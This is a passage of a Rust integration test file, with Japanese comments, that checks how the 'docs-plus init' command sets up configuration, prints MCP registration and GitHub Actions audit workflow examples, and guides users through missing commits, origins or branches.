//! `docs-plus init` の振る舞い。issue のシナリオをそのままテストにする。
mod common;

#[test]
fn init_prints_mcp_registration_examples() {
    let sandbox = common::Sandbox::repo("main");
    sandbox.write("documents/a.md", "# a\n");
    sandbox.commit("init");

    for config_message in ["作りました:", "すでにあります"] {
        let output = sandbox.docs_plus(&["init"]);
        assert_eq!(output.code, Some(0), "{}", output.stderr);

        let (setup_output, registration_output) = output
            .stdout
            .split_once("claude mcp add docs-plus -- docs-plus mcp\n")
            .expect("Claude Code の登録コマンドが出力されていません");
        assert!(
            setup_output.contains(config_message),
            "{config_message:?} が登録コマンドの前にありません\n{setup_output}"
        );
        assert!(
            registration_output.contains("docs-plus mcp --repo /path/to/repo"),
            "対象リポジトリを固定するコマンド例がありません"
        );
        let (_, json_output) = registration_output
            .split_once(".mcp.json の設定例")
            .expect(".mcp.json の設定例が出力されていません");
        let config = serde_json::Deserializer::from_str(json_output)
            .into_iter::<serde_json::Value>()
            .next()
            .expect("設定例に JSON がありません")
            .expect("設定例の JSON が不正です");
        let server = &config["mcpServers"]["docs-plus"];
        assert_eq!(server["command"], "docs-plus");
        assert_eq!(server["args"], serde_json::json!(["mcp"]));
        assert!(!sandbox.work.join(".mcp.json").exists());
    }
}

#[test]
fn init_prints_audit_workflow_example() {
    let sandbox = common::Sandbox::repo("main");
    sandbox.write("documents/a.md", "# a\n");
    sandbox.commit("init");

    for config_message in ["作りました:", "すでにあります"] {
        let output = sandbox.docs_plus(&["init"]);
        assert_eq!(output.code, Some(0), "{}", output.stderr);
        assert!(
            output.stdout.contains(config_message),
            "{config_message:?} が出力されていません\n{}",
            output.stdout
        );

        let (_, placement_hint) = output
            .stdout
            .split_once(".github/workflows/docs-plus-audit.yml")
            .expect("監査ワークフローの配置先が出力されていません");
        let (_, workflow_yaml) = placement_hint
            .split_once("\n\n")
            .expect("配置先の案内の後に監査ワークフローがありません");
        let workflow: serde_json::Value =
            serde_saphyr::from_str(workflow_yaml).expect("監査ワークフローの YAML が不正です");
        assert!(
            workflow["on"].get("pull_request").is_some(),
            "pull_request トリガーがありません"
        );
        assert_eq!(
            workflow["on"]["push"]["branches"],
            serde_json::json!(["main"])
        );
        assert!(workflow["on"].get("workflow_dispatch").is_some());
        assert_eq!(workflow["env"]["DOCS_PLUS_INSTALL"], "build");
        assert_eq!(workflow["permissions"]["contents"], "read");

        let audit = &workflow["jobs"]["audit"];
        let runner = audit["runs-on"]
            .as_str()
            .expect("監査ジョブにランナーの選択条件がありません");
        let expected_runner = r#"${{ github.event.repository.private &&
            github.event.pull_request.head.repo.full_name == github.repository &&
            vars.DOCS_PLUS_SELF_HOSTED == 'true' &&
            fromJSON('["self-hosted", "linux", "x64", "docs-plus-audit"]') ||
            'ubuntu-latest' }}"#;
        assert_eq!(
            runner.split_whitespace().collect::<Vec<_>>(),
            expected_runner.split_whitespace().collect::<Vec<_>>(),
            "監査ジョブのランナー選択条件が異なります"
        );

        let steps = audit["steps"]
            .as_array()
            .expect("監査ジョブの実行手順がありません");
        let [checkout, prepare, cache, install_step, audit_step] = steps.as_slice() else {
            panic!("チェックアウト、準備、キャッシュ、インストール、監査の手順が必要です");
        };
        assert!(
            checkout["uses"]
                .as_str()
                .is_some_and(|action| action.starts_with("actions/checkout@")),
            "最初の手順に actions/checkout が必要です"
        );
        assert_eq!(checkout["with"]["fetch-depth"], 0);
        assert_eq!(checkout["with"]["persist-credentials"], false);
        assert_eq!(prepare["id"], "prepare");
        assert!(prepare["run"].as_str().unwrap().contains("git ls-remote"));

        assert!(
            cache["uses"]
                .as_str()
                .unwrap()
                .starts_with("actions/cache@")
        );
        assert_eq!(
            cache["if"],
            "env.DOCS_PLUS_INSTALL == 'build' && runner.environment == 'github-hosted'"
        );
        assert_eq!(
            cache["with"]["path"],
            "${{ steps.prepare.outputs.root }}/bin/docs-plus"
        );
        assert!(
            cache["with"]["key"]
                .as_str()
                .unwrap()
                .ends_with("${{ steps.prepare.outputs.revision }}")
        );
        assert!(cache["with"].get("restore-keys").is_none());
        assert_eq!(
            install_step["if"],
            "env.DOCS_PLUS_INSTALL != 'build' || steps.cache.outputs.cache-hit != 'true'"
        );

        let install = install_step["run"]
            .as_str()
            .expect("docs-plus をインストールするスクリプトがありません");
        assert!(install.contains("case \"$DOCS_PLUS_INSTALL\" in"));
        assert!(install.contains("cargo +stable install --git"));
        assert!(install.contains("--rev \"$DOCS_PLUS_REVISION\""));
        assert!(install.contains("--root \"$INSTALL_ROOT\""));
        assert!(install.contains("/releases/$release/$DOCS_PLUS_ASSET"));
        assert_eq!(audit_step["if"], "github.event_name == 'pull_request'");
        assert_eq!(audit_step["run"], "\"$INSTALL_ROOT/bin/docs-plus\" audit");
        assert!(
            !sandbox
                .work
                .join(".github/workflows/docs-plus-audit.yml")
                .exists()
        );
    }
}

/// init: 設定ファイルを作る
mod creates_config {
    use crate::common::{Sandbox, count_lines};

    #[test]
    fn init_in_repo_without_config() {
        // 前提: コミットが1つ以上あり、`documents/` フォルダがあり、`.docs-plus/` が無いリポジトリ
        let sb = Sandbox::repo("trunk");
        sb.write("documents/a.md", "# a\n");
        sb.write(".gitignore", "target/\n");
        sb.commit("init");
        sb.add_origin("trunk");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: `.docs-plus/config.toml` ができ、文書フォルダに `documents`、公開ブランチに origin/HEAD が指すブランチが書かれる。
        //         `.gitignore` に `.docs-plus/config.local.toml` が足される。作ったファイルが表示される
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        let text = sb.read(".docs-plus/config.toml").expect("config.toml");
        let t: toml::Table = text.parse().unwrap();
        let docs = t["docs"].as_table().unwrap();
        let dirs: Vec<&str> = docs["dirs"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap())
            .collect();
        assert_eq!(dirs, vec!["documents"], "{msg}");
        assert_eq!(docs["public_branch"].as_str(), Some("trunk"), "{msg}");
        let gi = sb.read(".gitignore").unwrap();
        assert_eq!(count_lines(&gi, "target/"), 1, "{gi}");
        assert_eq!(count_lines(&gi, ".docs-plus/config.local.toml"), 1, "{gi}");
        assert!(
            r.stdout.contains("作りました: .docs-plus/config.toml"),
            "{msg}"
        );
        // 監査ワークフローの例も、push の対象が公開ブランチ（trunk）になる
        assert!(
            r.stdout
                .lines()
                .any(|l| l.trim_end() == "    branches: [trunk]"),
            "{msg}"
        );
        assert!(r.stdout.contains("公開ブランチ（trunk）"), "{msg}");
    }

    #[test]
    fn init_in_repo_with_existing_config() {
        // 前提: `.docs-plus/config.toml` があり、利用者が `public_branch` を書き換えている
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.commit("init");
        sb.add_origin("main");
        let first = sb.docs_plus(&["init"]);
        assert_eq!(
            first.code,
            Some(0),
            "stdout:\n{}\nstderr:\n{}",
            first.stdout,
            first.stderr
        );
        let edited = "[docs]\ndirs = [\"documents\"]\npublic_branch = \"release\"\n";
        sb.write(".docs-plus/config.toml", edited);

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: `.docs-plus/config.toml` の中身は変わらない。「すでにある」と表示される。`.gitignore` に同じ行が2回入ることもない
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert_eq!(
            sb.read(".docs-plus/config.toml").as_deref(),
            Some(edited),
            "{msg}"
        );
        assert!(r.stdout.contains("すでにあります"), "{msg}");
        let gi = sb.read(".gitignore").unwrap();
        assert_eq!(count_lines(&gi, ".docs-plus/config.local.toml"), 1, "{gi}");
    }

    #[test]
    fn init_outside_git_repo() {
        // 前提: git のリポジトリではないフォルダ
        let sb = Sandbox::plain_dir();

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 終了コード 2 で「git のリポジトリではありません」と表示され、`.docs-plus/` も `.gitignore` も作られない
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(2), "{msg}");
        assert!(r.stderr.contains("git のリポジトリではありません"), "{msg}");
        assert!(!sb.work.join(".docs-plus").exists(), "{msg}");
        assert!(!sb.work.join(".gitignore").exists(), "{msg}");
    }

    #[test]
    fn warns_when_broad_gitignore_blocks_config_toml() {
        // 前提: `.gitignore` に `.docs-plus/` のような広いルールがあり、設定ファイルがすでにある
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(".gitignore", ".docs-plus/\n");
        sb.write(".docs-plus/config.toml", "[docs]\n");
        sb.commit("init");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 終了コード 0 で、config.toml が無視されるという警告が出る（ファイルは書き換えない）
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(
            r.stdout
                .contains("注意: .docs-plus/config.toml が git に無視されます"),
            "{msg}"
        );
        assert!(
            !r.stdout
                .contains("config.local.toml が git に無視されません"),
            "{msg}"
        );
    }

    #[test]
    fn no_warning_for_plain_gitignore() {
        // 前提: 普通のリポジトリ
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.commit("init");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 警告は出ない
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(!r.stdout.contains("注意:"), "{msg}");
    }

    #[test]
    fn warns_when_gitignore_negation_unignores_config_local_toml() {
        // 前提: `.gitignore` の後ろの行が `config.local.toml` の無視を打ち消している
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(
            ".gitignore",
            ".docs-plus/config.local.toml\n!.docs-plus/config.local.toml\n",
        );
        sb.commit("init");

        // もし: `docs-plus init` を実行する（行はあるので足されない）
        let r = sb.docs_plus(&["init"]);

        // ならば: 無視されていないという警告が出る
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(
            r.stdout
                .contains("config.local.toml が git に無視されません"),
            "{msg}"
        );
    }

    #[test]
    fn suggests_git_rm_cached_when_config_local_toml_is_committed() {
        // 前提: 導入前に誰かが `.docs-plus/config.local.toml` をコミットしている
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(
            ".docs-plus/config.local.toml",
            "[user]\nname = \"someone\"\n",
        );
        sb.commit("init");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 終了コード 0 で、コミットから外す方法（ルートを指す git rm --cached :/...）を案内し、
        // コミットすると、ほかの人の手元からは pull で消えること、手で変えている人は pull が止まることも伝える。
        // .gitignore の行は足すので、.gitignore を確かめる警告は出ない
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(
            r.stdout
                .contains("config.local.toml がすでにコミットされています"),
            "{msg}"
        );
        assert!(
            r.stdout
                .contains("git rm --cached :/.docs-plus/config.local.toml"),
            "{msg}"
        );
        assert!(
            r.stdout
                .contains("コミットすると、ほかの人の手元からは pull で消えます"),
            "{msg}"
        );
        assert!(
            r.stdout.contains("手で変えている人は pull が止まる"),
            "{msg}"
        );
        assert!(
            !r.stdout
                .contains("config.local.toml が git に無視されません"),
            "{msg}"
        );
    }

    #[test]
    fn git_rm_cached_hint_works_from_subfolder() {
        // 前提: 導入前に誰かが `.docs-plus/config.local.toml` をコミットしている。`documents/` フォルダがある
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(
            ".docs-plus/config.local.toml",
            "[user]\nname = \"someone\"\n",
        );
        sb.commit("init");

        // もし: サブフォルダ `documents` を指して `docs-plus init` を実行する
        let r = sb.docs_plus(&["--repo", "documents", "init"]);

        // ならば: 終了コード 0 で、git rm --cached :/.docs-plus/config.local.toml を案内する。
        // 案内どおりに `documents` で打っても通り、コミットから外れる（手元のファイルは残る）
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(
            r.stdout
                .contains("git rm --cached :/.docs-plus/config.local.toml"),
            "{msg}"
        );
        sb.git(&[
            "-C",
            "documents",
            "rm",
            "--cached",
            "-q",
            ":/.docs-plus/config.local.toml",
        ]);
        let tracked = sb.git(&["ls-files"]);
        assert!(
            !tracked.contains(".docs-plus/config.local.toml"),
            "{tracked}"
        );
        assert!(sb.read(".docs-plus/config.local.toml").is_some(), "{msg}");
    }

    #[test]
    fn invalid_dirs_warns_without_stopping_init() {
        // 前提: `.docs-plus/config.toml` の `dirs` にリポジトリの外を指す値が書いてある（構文は正しい）
        let sb = Sandbox::repo("main");
        sb.write("documents/a.md", "# a\n");
        sb.write(".docs-plus/config.toml", "[docs]\ndirs = [\"../x\"]\n");
        sb.commit("init");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 終了コード 0 で、status などが止まることを注意として表示する
        let msg = format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr);
        assert_eq!(r.code, Some(0), "{msg}");
        assert!(
            r.stdout
                .contains("直さないと、status や search などがこのエラーで止まります"),
            "{msg}"
        );
        let status = sb.docs_plus(&["status"]);
        assert_ne!(status.code, Some(0), "{msg}");
    }
}

/// #19 init: 前提を確かめて案内する
mod checks_prereqs_and_guides {
    use crate::common::Sandbox;

    fn msg(r: &crate::common::Run) -> String {
        format!("stdout:\n{}\nstderr:\n{}", r.stdout, r.stderr)
    }

    #[test]
    fn init_in_empty_repo_without_commits() {
        // 前提: `git init` しただけで、コミットが1つも無いリポジトリ
        let sb = Sandbox::repo("main");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: エラーで終わらず、「コミットが無い」ことと初期コミットの手順が表示される
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        for want in [
            "コミットがありません",
            "初期コミットを作る手順",
            "git commit",
            "origin がありません",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
        assert!(sb.read(".docs-plus/config.toml").is_some(), "{m}");
    }

    #[test]
    fn init_in_repo_without_origin() {
        // 前提: コミットはあるが、`origin` が登録されていないリポジトリ
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 「origin が無い」ことと追加の手順が表示される
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        for want in [
            "[済] コミットがあります",
            "origin がありません",
            "git remote add origin",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
    }

    #[test]
    fn init_in_repo_with_prereqs_done() {
        // 前提: コミットも公開ブランチも `origin` もあるリポジトリ
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");
        sb.add_origin("main");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいると表示され、ブランチ保護で `.docs-plus/analytics/` への push を許す設定が要る、という案内も表示される
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        for want in [
            "前提は済んでいます",
            "ブランチ保護",
            ".docs-plus/analytics/",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
        assert!(!r.stdout.contains("[未]"), "{m}");
    }

    #[test]
    fn init_in_repo_with_unreadable_config() {
        // 前提: コミットも `origin` もあるが、`config.toml` に知らないキー（`dirz`）があって `Config::load` が失敗するリポジトリ
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        let broken = "[docs]\ndirz = []\n";
        sb.write(".docs-plus/config.toml", broken);
        sb.commit("init");
        sb.add_origin("main");

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: エラーで終わらず、「設定ファイルを読めない」ことと、ほかの前提の結果が表示される。`config.toml` は変わらない
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        for want in [
            "設定の読み込みに失敗しました",
            "dirz",
            "[済] コミットがあります",
            "[済] origin があります",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
        assert!(!r.stdout.contains("前提は済んでいます"), "{m}");
        assert_eq!(
            sb.read(".docs-plus/config.toml").as_deref(),
            Some(broken),
            "{m}"
        );
    }

    #[test]
    fn init_outside_repo_shows_how_to_start() {
        // 前提: git のリポジトリではないフォルダ
        let sb = Sandbox::plain_dir();

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 終了コード 2 で「git のリポジトリではありません」と、始め方（`git init -b main`）が表示される。何も作られない
        let m = msg(&r);
        assert_eq!(r.code, Some(2), "{m}");
        assert!(r.stderr.contains("git のリポジトリではありません"), "{m}");
        assert!(r.stderr.contains("git init -b main"), "{m}");
        assert!(!sb.work.join(".docs-plus").exists(), "{m}");
        assert!(!sb.work.join(".gitignore").exists(), "{m}");
    }

    #[test]
    fn init_suggests_push_when_public_branch_missing_on_origin() {
        // 前提: ローカルに公開ブランチ（main）があり origin もあるが、main は origin に push されていない
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");
        sb.add_origin("main");
        sb.git(&["branch", "release"]);
        sb.write(
            ".docs-plus/config.toml",
            "[docs]\npublic_branch = \"release\"\n",
        );

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 「前提は済んでいます」とは出ず、origin に無いことと `git push -u origin release` が表示される
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        assert!(!r.stdout.contains("前提は済んでいます"), "{m}");
        for want in [
            "[未] 公開ブランチ release はローカルにありますが、origin/release がありません",
            "最後に fetch した時点",
            "git push -u origin release",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
    }

    #[test]
    fn sync_hint_creates_local_public_branch_from_origin() {
        // 前提: 公開ブランチ（release）が origin にだけあり、ローカルに無い
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");
        sb.add_origin("main");
        sb.git(&["push", "-q", "origin", "HEAD:release"]);
        sb.git(&["fetch", "-q", "origin"]);
        sb.write(
            ".docs-plus/config.toml",
            "[docs]\npublic_branch = \"release\"\n",
        );

        // もし: `docs-plus init` を実行し、案内された `docs-plus sync` を実行する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert!(
            r.stdout
                .contains("ローカルにありません（origin/release はあります）"),
            "{m}"
        );
        assert!(r.stdout.contains("docs-plus sync"), "{m}");
        assert!(sb.git(&["branch", "--list", "release"]).is_empty());
        let s = sb.docs_plus(&["sync"]);

        // ならば: sync でローカルの release ができ、もう一度 init すると前提が済んでいる
        assert_eq!(s.code, Some(0), "{}", msg(&s));
        assert!(!sb.git(&["branch", "--list", "release"]).is_empty());
        let again = sb.docs_plus(&["init"]);
        assert!(
            again.stdout.contains("前提は済んでいます"),
            "{}",
            msg(&again)
        );
    }

    #[test]
    fn broken_config_checks_readable_public_branch_and_shows_real_error() {
        // 前提: config.toml に知らないキーがあり、config.local.toml の public_branch が release。release は origin にもローカルにもある
        let sb = Sandbox::repo("main");
        sb.write("README.md", "# r\n");
        sb.commit("init");
        sb.add_origin("main");
        sb.git(&["push", "-q", "origin", "HEAD:release"]);
        sb.git(&["fetch", "-q", "origin"]);
        sb.git(&["branch", "release"]);
        sb.write(
            ".docs-plus/config.toml",
            "[docs]\ndirz = []\npublic_branch = \"main\"\n",
        );
        sb.write(
            ".docs-plus/config.local.toml",
            "[docs]\npublic_branch = \"release\"\n",
        );

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: config.local.toml の値（release）で確かめたと表示され、読み込みエラーの文（dirz）がそのまま出る
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        for want in [
            "確かめる公開ブランチ: release（.docs-plus/config.local.toml の public_branch）",
            "[済] 公開ブランチ release があります",
            "設定の読み込みに失敗しました",
            "dirz",
        ] {
            assert!(r.stdout.contains(want), "{want} が無い\n{m}");
        }
        assert!(!r.stdout.contains("設定ファイルを読めません"), "{m}");
    }

    #[test]
    fn repo_option_outside_repo_suggests_checking_path() {
        // 前提: git のリポジトリではないフォルダ
        let sb = Sandbox::plain_dir();

        // もし: `docs-plus --repo <そのフォルダ> init` を実行する
        let path = sb.work.to_str().unwrap().to_string();
        let r = sb.docs_plus(&["--repo", &path, "init"]);

        // ならば: 終了コード 2 で「git のリポジトリではありません」と --repo のパスの確認が表示され、`git init` は勧めない
        let m = msg(&r);
        assert_eq!(r.code, Some(2), "{m}");
        assert!(r.stderr.contains("git のリポジトリではありません"), "{m}");
        assert!(r.stderr.contains("--repo で指定したパスを確かめて"), "{m}");
        assert!(!r.stderr.contains("git init"), "{m}");
        assert!(!sb.work.join(".docs-plus").exists(), "{m}");
    }

    #[test]
    fn initial_commit_steps_match_current_files_and_branch() {
        // 前提: 公開ブランチ名（main）と同じ名前のブランチで、コミットが無い
        let same = Sandbox::repo("main");
        let r = same.docs_plus(&["init"]);
        let m = msg(&r);
        // ならば: `git add` に .gitignore と config.toml が並び、`git branch -M` は出ない
        assert!(
            r.stdout
                .contains("git add :/.gitignore :/.docs-plus/config.toml"),
            "{m}"
        );
        assert!(!r.stdout.contains("git branch -M"), "{m}");

        // 前提: 別の名前（master）のブランチで、コミットが無い
        let other = Sandbox::repo("master");
        let r = other.docs_plus(&["init"]);
        // ならば: 公開ブランチ（main）に直す `git branch -M main` が出る
        assert!(r.stdout.contains("git branch -M main"), "{}", msg(&r));
    }

    #[test]
    fn initial_commit_steps_work_from_subfolder() {
        // 前提: コミットが無いリポジトリに、サブフォルダ `sub` がある
        let sb = Sandbox::repo("main");
        sb.write("sub/a.md", "# a\n");

        // もし: `sub` を指して `docs-plus init` を実行し、案内された `git add` を `sub` で打つ
        let r = sb.docs_plus(&["--repo", "sub", "init"]);
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        let add = r
            .stdout
            .lines()
            .map(str::trim)
            .find(|l| l.starts_with("git add "))
            .unwrap_or_else(|| panic!("git add の手順が無い\n{m}"));
        let mut args = vec!["-C", "sub"];
        args.extend(add.strip_prefix("git ").unwrap().split(' '));
        sb.git(&args);

        // ならば: .gitignore と config.toml がステージされる
        let staged = sb.git(&["diff", "--cached", "--name-only"]);
        assert!(staged.lines().any(|l| l == ".gitignore"), "{staged}\n{m}");
        assert!(
            staged.lines().any(|l| l == ".docs-plus/config.toml"),
            "{staged}\n{m}"
        );
    }

    #[test]
    fn fetch_hint_leads_to_done_when_origin_already_has_commits() {
        // 前提: GitHub 側（origin）にはすでにコミットがある（README を足して作ったなど）が、
        // ローカルは `git init` と `git remote add origin` をしただけで、まだ fetch していない
        let seed = Sandbox::repo("main");
        seed.write("README.md", "# r\n");
        seed.commit("init");
        seed.add_origin("main");
        let origin = seed.work.parent().unwrap().join("origin.git");
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);

        // もし: `docs-plus init` を実行する
        let r = sb.docs_plus(&["init"]);

        // ならば: 初期コミットの手順と一緒に、そのまま push すると断られる場合の道（fetch してやり直す）が表示される
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");
        assert!(r.stdout.contains("コミットがありません"), "{m}");
        assert!(
            r.stdout
                .contains("この手順の代わりに git fetch origin のあとで、もう一度 docs-plus init"),
            "{m}"
        );

        // もし: 案内のとおり fetch して init し直し、案内された `docs-plus sync` を実行する
        sb.git(&["fetch", "-q", "origin"]);
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert!(r.stdout.contains("[済] コミットがあります"), "{m}");
        assert!(r.stdout.contains("docs-plus sync"), "{m}");
        let s = sb.docs_plus(&["sync"]);
        assert_eq!(s.code, Some(0), "{}", msg(&s));

        // ならば: もう一度 init すると前提が済んでいる
        let again = sb.docs_plus(&["init"]);
        assert!(
            again.stdout.contains("前提は済んでいます"),
            "{}",
            msg(&again)
        );
    }

    #[test]
    fn fetch_hint_with_gitignore_on_origin_needs_moving_it_aside() {
        // 前提: origin に README と .gitignore があり、ローカルは `git init` と `git remote add origin` をしただけ
        let seed = Sandbox::repo("main");
        seed.write("README.md", "# r\n");
        seed.write(".gitignore", "target/\n");
        seed.commit("init");
        seed.add_origin("main");
        let origin = seed.work.parent().unwrap().join("origin.git");
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);

        // もし: init して、案内のとおり fetch・init・sync する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert!(
            r.stdout
                .contains(".gitignore、.docs-plus/config.toml のどちらかがあれば（片方だけでも）"),
            "{m}"
        );
        sb.git(&["fetch", "-q", "origin"]);
        sb.docs_plus(&["init"]);
        let s = sb.docs_plus(&["sync"]);

        // ならば: init が作った .gitignore で sync が止まる（案内のとおり）
        assert_ne!(s.code, Some(0), "{}", msg(&s));
        assert!(s.stderr.contains(".gitignore"), "{}", msg(&s));

        // もし: .gitignore を退避して sync し、もう一度 init する（init が作った config.toml も案内どおり退避する）
        std::fs::rename(sb.work.join(".gitignore"), sb.work.join("gitignore.bak")).unwrap();
        std::fs::rename(
            sb.work.join(".docs-plus/config.toml"),
            sb.work.join("config.toml.bak"),
        )
        .unwrap();
        let s = sb.docs_plus(&["sync"]);
        assert_eq!(s.code, Some(0), "{}", msg(&s));
        let again = sb.docs_plus(&["init"]);

        // ならば: GitHub 側の .gitignore に config.local.toml の行が足され、前提が済んでいる
        let m = msg(&again);
        assert!(
            again
                .stdout
                .contains("足しました: .gitignore に .docs-plus/config.local.toml"),
            "{m}"
        );
        assert!(again.stdout.contains("前提は済んでいます"), "{m}");
        assert_eq!(
            sb.read(".gitignore").as_deref(),
            Some("target/\n.docs-plus/config.local.toml\n"),
            "{m}"
        );
    }

    #[test]
    fn fetch_hint_with_config_on_origin_keeps_the_github_config() {
        // 前提: origin に README と .docs-plus/config.toml があり、ローカルは `git init` と `git remote add origin` をしただけ
        let theirs = "[docs]\ndirs = [\"team-docs\"]\n";
        let seed = Sandbox::repo("main");
        seed.write("README.md", "# r\n");
        seed.write(".docs-plus/config.toml", theirs);
        seed.commit("init");
        seed.add_origin("main");
        let origin = seed.work.parent().unwrap().join("origin.git");
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);

        // もし: init の案内のとおり fetch して init し、sync する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert!(
            r.stdout
                .contains(".gitignore、.docs-plus/config.toml のどちらかがあれば（片方だけでも）"),
            "{m}"
        );
        sb.git(&["fetch", "-q", "origin"]);
        sb.docs_plus(&["init"]);
        let s = sb.docs_plus(&["sync"]);

        // ならば: init が作った config.toml で sync が止まる（案内のとおり）
        assert_ne!(s.code, Some(0), "{}", msg(&s));
        assert!(s.stderr.contains("config.toml"), "{}", msg(&s));

        // もし: 案内された退避（.gitignore と config.toml）をして sync し、もう一度 init する
        std::fs::rename(sb.work.join(".gitignore"), sb.work.join("gitignore.bak")).unwrap();
        std::fs::rename(
            sb.work.join(".docs-plus/config.toml"),
            sb.work.join("config.toml.bak"),
        )
        .unwrap();
        let s = sb.docs_plus(&["sync"]);
        assert_eq!(s.code, Some(0), "{}", msg(&s));
        let again = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいて、GitHub 側の config.toml の中身が残る
        let m = msg(&again);
        assert!(again.stdout.contains("前提は済んでいます"), "{m}");
        assert_eq!(
            sb.read(".docs-plus/config.toml").as_deref(),
            Some(theirs),
            "{m}"
        );
    }

    #[test]
    fn guides_to_create_public_branch_from_origin_when_head_has_no_commit() {
        // 前提: origin には master だけがあり、ローカルは `git init -b main` と remote add と fetch だけ。公開ブランチは main
        let seed = Sandbox::repo("master");
        seed.write("README.md", "# r\n");
        seed.commit("init");
        seed.add_origin("master");
        let origin = seed.work.parent().unwrap().join("origin.git");
        let sb = Sandbox::repo("main");
        sb.git(&["remote", "add", "origin", origin.to_str().unwrap()]);
        sb.git(&["fetch", "-q", "origin"]);
        sb.write(
            ".docs-plus/config.local.toml",
            "[docs]\npublic_branch = \"main\"\n",
        );

        // もし: init する
        let r = sb.docs_plus(&["init"]);
        let m = msg(&r);
        assert_eq!(r.code, Some(0), "{m}");

        // ならば: そのままでは失敗する git branch main を案内せず、origin のブランチから作る道を案内する
        assert!(
            !r.stdout.contains("作る手順（今のブランチから作る場合）"),
            "{m}"
        );
        assert!(r.stdout.contains("git switch -c main origin/master"), "{m}");

        // もし: 案内のコマンドを実行する
        sb.git(&["switch", "-c", "main", "origin/master"]);
        sb.git(&["push", "-q", "-u", "origin", "main"]);
        let again = sb.docs_plus(&["init"]);

        // ならば: 前提が済んでいる
        assert!(
            again.stdout.contains("前提は済んでいます"),
            "{}",
            msg(&again)
        );
    }

    /// origin に master と develop があり、ローカルは remote add と fetch だけで、公開ブランチは main。
    /// origin/HEAD を作るかどうかは呼び出し側が決める（git の版によっては fetch しても origin/HEAD ができない）。
    /// origin.git を置く seed も一緒に返す（落とすと一時フォルダが消える）
    fn sandbox_with_two_origin_branches() -> (Sandbox, Sandbox) {
        let seed = Sandbox::repo("master");
        seed.write("README.md", "# r\n");
        seed.commit("init");
        seed.add_origin("master");
        seed.git(&["push", "-q", "origin", "master:develop"]);
        let origin = seed.work.parent().unwrap().join("origin.git");
